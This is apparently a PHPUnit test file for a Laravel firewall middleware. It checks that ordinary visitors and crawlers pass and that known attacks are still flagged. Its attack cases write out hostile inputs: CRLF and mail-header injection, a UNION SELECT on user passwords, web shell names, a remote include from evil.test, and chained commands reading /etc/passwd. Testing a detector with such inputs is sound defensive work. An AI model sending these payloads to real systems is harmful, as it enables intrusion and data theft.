<?php

namespace Dhanush167\ThreatDetection\Tests\Feature;

use Dhanush167\ThreatDetection\Http\Middleware\FirewallMiddleware;
use Dhanush167\ThreatDetection\Tests\FirewallTestCase;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;

/**
 * False positives found on a live site, each of which enforce mode would have
 * refused or which filled its log, and next to each the attack the same rule is
 * there for.
 *
 * Forms are sent as a browser sends them: urlencoded, with a Content-Length.
 * The framework's test client sends neither, so the still-encoded body was never
 * read in a test and nobody saw that every message with a line break was refused.
 */
class RealVisitorFalsePositiveTest extends FirewallTestCase
{
    private const BROWSER = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';

    /** @return array<string, array{0: Request}> */
    public static function ordinaryRequests(): array
    {
        return [
            'a message of two lines' => [self::form(['message' => "Hello,\r\nDo you have a room in May?"])],
            'a message of many lines' => [self::form(['message' => "Dear team,\n\n\nLocation: Ahangama\nTo: the manager\n\nThanks"])],
            'an accented letter' => [self::form(['message' => 'Une chambre réservée'])],
            'a pound sign' => [self::form(['message' => 'Is it £90 a night?'])],
            'an international name' => [self::form(['name' => 'Zoë Müller', 'message' => 'Hi'])],
            'a no-break space pasted from a document' => [self::form(['message' => "Two\u{00a0}rooms, 14\u{00a0}May"])],
            'an accent escaped by a JSON client' => [self::jsonBody('{"name":"Ren\u00e9","price":"\u00a390"}')],
            'a Google link' => [self::page('/?sa=X&ved=2ahUKEwsOabC99x')],
            'a hexadecimal trace id' => [self::page('/robots.txt', ['HTTP_TRACEPARENT' => '00-4bf92f3577b34da6a3ce929d0c99e736-00f067aa0ba902b7-01'])],
            'an ETag' => [self::page('/', ['HTTP_IF_NONE_MATCH' => '"1a2c99f0"'])],
            'an ETag that starts with the name of a shell' => [self::page('/', ['HTTP_IF_NONE_MATCH' => '"c99f01a2"'])],
            'WSO2, which is a product' => [self::page('/?q=wso2+identity+server')],
        ];
    }

    #[Test]
    #[DataProvider('ordinaryRequests')]
    public function an_ordinary_visitor_is_not_flagged(Request $request): void
    {
        [$status, $labels] = $this->visit($request);

        $this->assertSame([], $labels);
        $this->assertSame(200, $status);
    }

    /** @return array<string, array{0: string}> */
    public static function crawlers(): array
    {
        return [
            'ChatGPT' => ['Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0; +https://openai.com/bot'],
            'GPTBot' => ['Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)'],
            'ClaudeBot' => ['Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)'],
            'Googlebot' => ['Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'],
        ];
    }

    #[Test]
    #[DataProvider('crawlers')]
    public function a_crawler_is_not_a_command_injection(string $agent): void
    {
        [$status, $labels] = $this->visit(self::page('/promotion', ['HTTP_USER_AGENT' => $agent, 'HTTP_ACCEPT' => 'text/html, */*; q=0.8']));

        $this->assertNotContains('[middleware] Command Chain Injection', $labels);
        $this->assertSame(200, $status);
    }

    /** @return array<string, array{0: Request, 1: string}> */
    public static function attacks(): array
    {
        return [
            'a line break in a URL' => [self::page('/?next=value%0d%0aSet-Cookie:%20admin=1'), 'CRLF Injection'],
            'a bare line feed in a URL' => [self::page('/?next=value%0aSet-Cookie:%20admin=1'), 'LF Injection'],
            'a response header in a form' => [self::form(['next' => "/home\r\nSet-Cookie: admin=1"]), 'CRLF Injection'],
            'a mail header in a contact form' => [self::form(['email' => "a@example.test\nBcc: many@example.test"]), 'LF Injection'],
            'a mail header after a space' => [self::form(['email' => "a@example.test\r\n Content-Type : text/html"]), 'CRLF Injection'],
            'a mail header after blank lines' => [self::form(['email' => "a@example.test\n\n\nBcc: many@example.test"]), 'LF Injection'],
            'an encoded line break in a form' => [self::form(['next' => 'value%0d%0aX-Injected: yes']), 'CRLF Injection'],
            'an escaped tag in a form' => [self::form(['q' => '\u003cscript\u003ealert(1)']), 'Unicode Escape Evasion'],
            'an escaped keyword in JSON' => [self::jsonBody('{"q":"\u0055NION \u0053ELECT"}'), 'Unicode Escape Evasion'],
            'an injection spaced with no-break spaces' => [self::page('/?q=' . urlencode("1'\u{00a0}UNION\u{00a0}SELECT\u{00a0}password\u{00a0}FROM\u{00a0}users")), 'SQL Injection UNION'],
            'a shell by name' => [self::form(['x' => 'c99shell upload']), 'Web Shell Signature'],
            'a shell by file' => [self::page('/uploads/c99.php'), 'Web Shell Signature'],
            'a versioned shell by file' => [self::page('/uploads/wso2.5.php'), 'Web Shell Signature'],
            'a shell included from elsewhere' => [self::page('/?page=http://evil.test/r57.txt'), 'Web Shell Signature'],
            'b374k' => [self::page('/?q=b374k'), 'Web Shell Signature'],
            'a chained command in a form' => [self::form(['host' => '127.0.0.1 ; id']), 'Command Chain Injection'],
            'a chained command in a User-Agent' => [self::page('/', ['HTTP_USER_AGENT' => 'x; cat /etc/passwd']), 'RCE Chained Command'],
        ];
    }

    #[Test]
    #[DataProvider('attacks')]
    public function the_attack_the_rule_is_for_is_still_found(Request $request, string $label): void
    {
        $labels = array_map(static fn (string $type): string => (string) preg_replace('/^\[[^]]+] /', '', $type), $this->visit($request)[1]);

        $this->assertContains($label, $labels);
    }

    /** @return array{0: int, 1: array<int, string>} the status, and the types recorded */
    private function visit(Request $request): array
    {
        $response = $this->app->make(FirewallMiddleware::class)->handle($request, static fn () => response('ok'));
        $this->app->terminate();

        return [$response->getStatusCode(), DB::table('threat_logs')->orderBy('id')->pluck('type')->all()];
    }

    /** @param  array<string, string>  $server */
    private static function page(string $uri, array $server = []): Request
    {
        return Request::create('https://example.test' . $uri, 'GET', server: $server + self::client());
    }

    /** @param  array<string, string>  $fields */
    private static function form(array $fields): Request
    {
        $body = http_build_query($fields);

        return Request::create('https://example.test/contact', 'POST', $fields, server: [
            'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
            'CONTENT_LENGTH' => (string) strlen($body),
        ] + self::client(), content: $body);
    }

    private static function jsonBody(string $body): Request
    {
        return Request::create('https://example.test/api/contact', 'POST', server: [
            'CONTENT_TYPE' => 'application/json',
            'CONTENT_LENGTH' => (string) strlen($body),
        ] + self::client(), content: $body);
    }

    /** @return array<string, string> */
    private static function client(): array
    {
        return ['HTTP_USER_AGENT' => self::BROWSER, 'REMOTE_ADDR' => '198.51.100.7'];
    }
}
